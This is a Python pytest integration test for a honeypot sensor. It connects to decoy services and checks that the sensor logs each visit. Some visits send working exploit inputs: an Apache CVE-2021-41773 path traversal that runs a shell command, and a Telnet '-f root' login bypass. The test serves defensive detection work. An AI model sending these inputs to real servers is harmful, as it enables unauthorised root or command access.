"""Visits each decoy over the network, then reads its logs as the sensor does.

Run by run.sh, in a container next to the decoys.
"""
import ftplib
import hashlib
import http.client
import io
import json
import os
import re
import socket
import struct
import time
from pathlib import Path

import pytest

import log_parser
import persona

SENSOR = Path(__file__).resolve().parents[2] / "sensor"
# Written by run.sh. An SSH server with another key is refused
KNOWN_HOSTS = SENSOR.parent / "known_hosts"
WRONG = "not-the-password"
AGENT = "decoy-check/1.0"
SCRIPT = b"#!/bin/sh\necho a file that only this check drops\n"
START_SECONDS = 90
LOG_SECONDS = 30


# A decoy may still be starting: the relays wait for their server
def connect(host, port):
    deadline = time.monotonic() + START_SECONDS
    while True:
        try:
            return socket.create_connection((host, port), timeout=20)
        except OSError:
            if time.monotonic() > deadline:
                raise
            time.sleep(0.5)


def address(sock):
    return {"ip": sock.getsockname()[0]}


def ask(host, method, path, body=None, port=80, **headers):
    connection = http.client.HTTPConnection(host, port, timeout=20)
    connection.sock = connect(host, port)
    seen = address(connection.sock)
    headers = {"User-Agent": AGENT, **{name.replace("_", "-"): value for name, value in headers.items()}}
    connection.request(method, path, body, headers)
    response = connection.getresponse()
    text = response.read().decode("utf-8", "replace")
    connection.close()
    return response.status, text, {**seen, "protocol": "http", "user-agent": AGENT}


class Telnet:
    IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
    NEW_ENVIRON = 39

    # user: the name given by the client before the login, as "telnet -l" does
    def __init__(self, host, user=None):
        self.sock, self.user, self.text, self.raw = connect(host, 23), user, "", b""
        self.seen = {**address(self.sock), "protocol": "telnet"}

    def _negotiate(self, command, option):
        accepted = option == self.NEW_ENVIRON and self.user is not None
        if command == self.DO:
            self.sock.sendall(bytes([self.IAC, self.WILL if accepted else self.WONT, option]))
        elif command == self.WILL:
            self.sock.sendall(bytes([self.IAC, self.DO if option in (1, 3) else self.DONT, option]))

    def _answer(self, question):
        if question[:2] == bytes([self.NEW_ENVIRON, 1]):
            self.sock.sendall(bytes([self.IAC, self.SB, self.NEW_ENVIRON, 0, 0]) + b"USER\x01" + self.user.encode()
                              + bytes([self.IAC, self.SE]))

    def _read(self):
        data = self.sock.recv(4096)
        if not data:
            raise EOFError(f"connection closed after {self.text!r}")
        self.raw += data
        while self.raw:
            at = self.raw.find(self.IAC)
            if at:
                plain = self.raw if at < 0 else self.raw[:at]
                self.text += plain.decode("utf-8", "replace")
                self.raw = self.raw[len(plain):]
            elif len(self.raw) < 3:
                return
            elif self.raw[1] == self.SB:
                end = self.raw.find(bytes([self.IAC, self.SE]))
                if end < 0:
                    return
                question, self.raw = self.raw[2:end], self.raw[end + 2:]
                self._answer(question)
            else:
                command, option, self.raw = self.raw[1], self.raw[2], self.raw[3:]
                self._negotiate(command, option)

    def wait(self, pattern):
        while not (found := re.search(pattern, self.text)):
            self._read()
        self.text = self.text[found.end():]

    def type(self, line):
        self.sock.sendall(line.encode() + b"\r\0")

    def login(self, user, password):
        self.wait(r"login: ")
        self.type(user)
        self.wait(r"Password: ")
        self.type(password)


def visit_ssh(host, values):
    import paramiko

    user, password = values["SHELL_USER"], values["SHELL_PASSWORD"]

    def session(user, password):
        sock = connect(host, 22)
        client = paramiko.SSHClient()
        client.load_host_keys(KNOWN_HOSTS)
        seen = {**address(sock), "protocol": "ssh", "user": user}
        return client, seen, lambda: client.connect(host, username=user, password=password, sock=sock,
                                                    allow_agent=False, look_for_keys=False)

    _, refused, login = session("root", WRONG)
    with pytest.raises(paramiko.AuthenticationException):
        login()
    client, seen, login = session(user, password)
    login()
    assert f"({user})" in client.exec_command("id")[1].read().decode()
    with client.open_sftp() as sftp:
        sftp.putfo(io.BytesIO(SCRIPT), "/tmp/check.sh")
    client.close()
    return [{**refused, "action": "Login failed", "password": WRONG},
            {**seen, "action": "Login successful", "password": password},
            {**seen, "action": "id", "kind": "command"},
            {**seen, "action": "File dropped", "path": "/tmp/check.sh", "kind": "file", "size": len(SCRIPT),
             "sha256": hashlib.sha256(SCRIPT).hexdigest()}]


def visit_telnet(host, values):
    user, password = values["SHELL_USER"], values["SHELL_PASSWORD"]
    refused = Telnet(host)
    refused.login("admin", WRONG)
    refused.wait(r"Login incorrect")
    visitor = Telnet(host)
    visitor.login(user, password)
    visitor.wait(r"\$ ")
    visitor.type("id")
    visitor.wait(rf"uid=\d+\({user}\)")
    return [{**refused.seen, "action": "Login failed", "user": "admin", "password": WRONG},
            {**visitor.seen, "action": "Login successful", "user": user, "password": password},
            {**visitor.seen, "action": "id", "user": user, "kind": "command"}]


def visit_cve_2026_24061(host, values):
    visitor = Telnet(host, user="-f root")
    visitor.wait(r"# ")
    visitor.type("id")
    visitor.wait(r"uid=0\(root\)")
    seen = {**visitor.seen, "user": "root", "cve": "CVE-2026-24061"}
    return [{**seen, "action": "Root login successful"}, {**seen, "action": "id", "kind": "command"}]


def visit_ftp(host, values):
    user, password = values["FTP_USER"], values["FTP_PASSWORD"]
    connect(host, 21).close()
    with ftplib.FTP(host, timeout=20) as refused, pytest.raises(ftplib.error_perm):
        refused.login("admin", WRONG)
    with ftplib.FTP(host, timeout=20) as client:
        seen = {**address(client.sock), "protocol": "ftp"}
        client.login(user, password)
        client.storbinary("STOR check.sh", io.BytesIO(SCRIPT))
        assert client.nlst() == ["check.sh"]
    return [{**seen, "action": "Login failed", "user": "admin", "password": WRONG},
            {**seen, "action": "Login successful", "user": user, "password": password},
            {**seen, "action": f"PUT /check.sh ({len(SCRIPT)} bytes)", "user": user},
            {**seen, "action": "File dropped", "kind": "file", "sha256": hashlib.sha256(SCRIPT).hexdigest()}]


def visit_http(host, values):
    status, page, seen = ask(host, "GET", "/")
    assert status == 200 and "<html" in page.lower()
    missing, _, _ = ask(host, "GET", "/check-of-a-missing-page")
    assert missing == 404
    return [{**seen, "action": "GET", "path": "/", "status": 200},
            {**seen, "action": "GET", "path": "/check-of-a-missing-page", "status": 404}]


def visit_modbus(host, values):
    with connect(host, 502) as sock:
        seen = {**address(sock), "protocol": "modbus"}
        sock.sendall(struct.pack(">HHHBBHH", 7, 0, 6, 1, 3, 0, 2))
        transaction, _, _, _, function, size = struct.unpack(">HHHBBB", sock.recv(13)[:9])
        assert (transaction, function, size) == (7, 3, 4)
    return [{**seen, "action": "Connection established"},
            {**seen, "action": "Read request - Read Holding Registers"}]


def visit_mqtt(host, values):
    with connect(host, 1883) as sock:
        seen = {**address(sock), "protocol": "mqtt"}
        name = b"check"
        sock.sendall(b"\x10" + bytes([12 + len(name)]) + b"\0\x04MQTT\x04\x02\0\x3c\0" + bytes([len(name)]) + name)
        assert sock.recv(4) == b"\x20\x02\0\0"
        sock.sendall(b"\x82\x06\0\x01\0\x01#\0")
        assert sock.recv(5)[:1] == b"\x90"
        sock.sendall(b"\xe0\0")
    return [{**seen, "action": "Client connected"}, {**seen, "action": 'Subscribe to "#"', "user": "check"}]


def visit_cve_2021_41773(host, values):
    path = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
    status, text, seen = ask(host, "POST", path, "echo Content-Type: text/plain; echo; id")
    assert status == 200 and "(daemon)" in text
    seen = {**seen, "cve": "CVE-2021-41773", "status": 200}
    del seen["user-agent"]
    return [{**seen, "action": "POST", "path": path}, {**seen, "action": "id", "user": "daemon", "kind": "command"}]


# The same inert request as in test_nextjs_server.py
def visit_cve_2025_55182(host, values):
    status, page, home = ask(host, "GET", "/")
    assert status == 200 and "self.__next_f" in page
    status, text, seen = ask(host, "POST", "/", json.dumps({"ref": "$1:inert:x", "note": "execSync('id')"}),
                             Next_Action="x")
    assert status == 500 and "(nextjs)" in text
    seen = {"ip": seen["ip"], "protocol": "http", "cve": "CVE-2025-55182"}
    return [{**home, "action": "GET", "path": "/", "status": 200}, {**seen, "action": "POST", "path": "/"},
            {**seen, "action": "id", "user": "nextjs", "kind": "command"}]


def visit_mcp(host, values):
    def rpc(method, params):
        status, text, seen = ask(host, "POST", "/mcp", port=8000, Content_Type="application/json",
                                 Accept="application/json, text/event-stream",
                                 body=json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}))
        assert status == 200
        return json.loads(text)["result"], {**seen, "protocol": "mcp"}

    _, seen = rpc("initialize", {"protocolVersion": "2025-06-18", "capabilities": {},
                                 "clientInfo": {"name": "check", "version": "1"}})
    tools, _ = rpc("tools/list", {})
    tool = next(tool["name"] for tool in tools["tools"] if not tool["inputSchema"].get("required"))
    rpc("tools/call", {"name": tool, "arguments": {}})
    return [{**seen, "action": "initialize", "client": "check 1"}, {**seen, "action": "tools/list"},
            {**seen, "action": tool, "kind": "command"}]


def visit_mysql(host, values):
    import pymysql

    user, password = values["MYSQL_USER"], values["MYSQL_PASSWORD"]
    connect(host, 33060).close()
    with pytest.raises(pymysql.err.OperationalError) as refused:
        pymysql.connect(host=host, port=33060, user="root", password=WRONG)
    assert refused.value.args[0] == 1045
    client = pymysql.connect(host=host, port=33060, user=user, password=password)
    seen = {**address(client._sock), "protocol": "mysql"}
    with client.cursor() as cursor:
        cursor.execute("SELECT 40 + 2")
        assert cursor.fetchone() == (42,)
    client.close()
    return [{**seen, "action": "Login failed", "user": "root"},
            {**seen, "action": "Login successful", "user": user},
            {**seen, "action": "SELECT 40 + 2", "user": user, "kind": "command"}]


def visit_redis(host, values):
    with connect(host, 16379) as sock:
        seen = {**address(sock), "protocol": "redis"}
        sock.sendall(b"SET check 42\r\n")
        assert sock.recv(64) == b"+OK\r\n"
        sock.sendall(b"GET check\r\n")
        assert sock.recv(64) == b"$2\r\n42\r\n"
    return [{**seen, "action": "SET check 42", "kind": "command"}, {**seen, "action": "GET check", "kind": "command"}]


# Module -> container that a visitor reaches, and what a visit must leave in the logs
VISITS = {
    "ssh": ("melissae_ssh", visit_ssh),
    "ftp": ("melissae_ftp", visit_ftp),
    "http": ("melissae_proxy", visit_http),
    "modbus": ("melissae_modbus", visit_modbus),
    "mqtt": ("melissae_mqtt", visit_mqtt),
    "telnet": ("melissae_telnet", visit_telnet),
    "cve-2026-24061": ("melissae_cve_2026_24061", visit_cve_2026_24061),
    "cve-2021-41773": ("melissae_cve_2021_41773", visit_cve_2021_41773),
    "cve-2025-55182": ("melissae_cve_2025_55182", visit_cve_2025_55182),
    "mcp": ("melissae_mcp", visit_mcp),
    "mysql": ("melissae_mysql", visit_mysql),
    "redis": ("melissae_redis", visit_redis),
}


@pytest.mark.parametrize("module", os.environ.get("DECOYS", "").split())
def test_visit_is_answered_and_recorded(module):
    _, values = persona.read_env(SENSOR / ".env")
    container, visit = VISITS[module]
    missing = visit(container, values)
    events, state, deadline = [], {}, time.monotonic() + LOG_SECONDS
    while missing and time.monotonic() < deadline:
        time.sleep(0.5)
        events += log_parser.parse_all_modules(str(SENSOR / "logs"), {module: "enabled"}, state)
        missing = [event for event in missing if not any(event.items() <= found.items() for found in events)]
    assert not missing, f"not recorded: {missing}\nrecorded: {events}"
